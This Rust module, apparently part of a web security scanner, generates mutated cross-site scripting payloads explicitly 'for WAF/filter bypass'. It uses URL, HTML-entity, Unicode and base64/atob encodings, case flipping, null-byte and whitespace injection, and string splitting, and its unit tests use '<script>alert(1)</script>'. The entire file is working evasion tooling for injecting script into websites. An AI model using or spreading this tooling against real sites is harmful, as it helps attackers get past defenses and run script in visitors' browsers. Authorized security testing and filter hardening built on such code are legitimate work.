//! Advanced XSS payload mutations for WAF/filter bypass.
//!
//! Generates mutated variants of base payloads using encoding,
//! case manipulation, and obfuscation techniques.

/// Generate all mutations for a base XSS payload.
pub fn generate_all_mutations(payload: &str) -> Vec<(String, &'static str)> {
    let mut mutations = Vec::new();

    mutations.extend(double_url_encode(payload));
    mutations.extend(html_entity_encode(payload));
    mutations.extend(unicode_escape(payload));
    mutations.extend(case_flipped(payload));
    mutations.extend(null_byte_inject(payload));
    mutations.extend(whitespace_inject(payload));
    mutations.extend(js_string_concat(payload));
    mutations.extend(atob_bypass(payload));
    mutations.extend(template_literal(payload));

    mutations
}

/// Double URL encode the payload.
pub fn double_url_encode(payload: &str) -> Vec<(String, &'static str)> {
    let once = urlencoding::encode(payload);
    let twice = urlencoding::encode(&once);
    vec![
        (once.to_string(), "Single URL encoded"),
        (twice.to_string(), "Double URL encoded"),
    ]
}

/// HTML entity encode each character.
pub fn html_entity_encode(payload: &str) -> Vec<(String, &'static str)> {
    let encoded: String = payload
        .chars()
        .map(|c| format!("&#{};", c as u32))
        .collect();
    vec![(encoded, "HTML entity decimal encoded")]
}

/// Unicode escape encode characters.
pub fn unicode_escape(payload: &str) -> Vec<(String, &'static str)> {
    let escaped: String = payload
        .chars()
        .map(|c| format!("\\u{:04x}", c as u32))
        .collect();
    vec![(escaped, "Unicode escape encoded")]
}

/// Flip case of alphabetic characters randomly.
pub fn case_flipped(payload: &str) -> Vec<(String, &'static str)> {
    let flipped: String = payload
        .chars()
        .map(|c| {
            if c.is_ascii_uppercase() {
                c.to_ascii_lowercase()
            } else if c.is_ascii_lowercase() {
                c.to_ascii_uppercase()
            } else {
                c
            }
        })
        .collect();
    if flipped != payload {
        vec![(flipped, "Case flipped")]
    } else {
        vec![]
    }
}

/// Inject null bytes between characters.
pub fn null_byte_inject(payload: &str) -> Vec<(String, &'static str)> {
    let injected: String = payload.chars().flat_map(|c| vec![c, '\0']).collect();
    vec![(injected, "Null byte injection")]
}

/// Inject whitespace (tabs, newlines) between characters.
pub fn whitespace_inject(payload: &str) -> Vec<(String, &'static str)> {
    let with_tabs: String = payload.chars().flat_map(|c| vec![c, '\t']).collect();
    let with_newlines: String = payload.chars().flat_map(|c| vec![c, '\n']).collect();
    vec![
        (with_tabs, "Tab injection"),
        (with_newlines, "Newline injection"),
    ]
}

/// Split payload using JS string concatenation.
pub fn js_string_concat(payload: &str) -> Vec<(String, &'static str)> {
    if payload.len() < 4 {
        return vec![];
    }
    let mid = payload.len() / 2;
    let (first, second) = payload.split_at(mid);
    let concatenated = format!("'{}'+'{}'", first, second);
    vec![(concatenated, "JS string concatenation")]
}

/// Base64 bypass using atob().
pub fn atob_bypass(payload: &str) -> Vec<(String, &'static str)> {
    use base64::Engine;
    let encoded = base64::engine::general_purpose::STANDARD.encode(payload);
    let bypass = format!("atob('{}')", encoded);
    vec![(bypass, "Base64 atob bypass")]
}

/// Template literal bypass.
pub fn template_literal(payload: &str) -> Vec<(String, &'static str)> {
    let template = format!("`{}`", payload);
    vec![(template, "Template literal")]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn generate_all_mutations_returns_variants() {
        let mutations = generate_all_mutations("<script>alert(1)</script>");
        assert!(mutations.len() >= 10);
    }

    #[test]
    fn double_url_encode_produces_two() {
        let result = double_url_encode("test");
        assert_eq!(result.len(), 2);
        assert!(result[0].1.contains("Single"));
        assert!(result[1].1.contains("Double"));
    }

    #[test]
    fn html_entity_encode_produces_entities() {
        let result = html_entity_encode("AB");
        assert_eq!(result.len(), 1);
        assert!(result[0].0.contains("&#"));
    }

    #[test]
    fn unicode_escape_produces_escapes() {
        let result = unicode_escape("AB");
        assert_eq!(result.len(), 1);
        assert!(result[0].0.contains("\\u00"));
    }

    #[test]
    fn case_flipped_inverts_case() {
        let result = case_flipped("Script");
        assert_eq!(result.len(), 1);
        assert_eq!(result[0].0, "sCRIPT");
    }

    #[test]
    fn case_flipped_no_change_returns_empty() {
        let result = case_flipped("123!@#");
        assert!(result.is_empty());
    }

    #[test]
    fn null_byte_inject_adds_nulls() {
        let result = null_byte_inject("AB");
        assert_eq!(result.len(), 1);
        assert!(result[0].0.contains('\0'));
    }

    #[test]
    fn whitespace_inject_produces_two() {
        let result = whitespace_inject("AB");
        assert_eq!(result.len(), 2);
        assert!(result[0].0.contains('\t'));
        assert!(result[1].0.contains('\n'));
    }

    #[test]
    fn js_string_concat_splits() {
        let result = js_string_concat("alert(1)");
        assert_eq!(result.len(), 1);
        assert!(result[0].0.contains("+'"));
    }

    #[test]
    fn js_string_concat_short_payload_returns_empty() {
        let result = js_string_concat("ab");
        assert!(result.is_empty());
    }

    #[test]
    fn atob_bypass_produces_atob() {
        let result = atob_bypass("test");
        assert_eq!(result.len(), 1);
        assert!(result[0].0.starts_with("atob('"));
    }

    #[test]
    fn template_literal_wraps_in_backticks() {
        let result = template_literal("alert(1)");
        assert_eq!(result.len(), 1);
        assert_eq!(result[0].0, "`alert(1)`");
    }
}
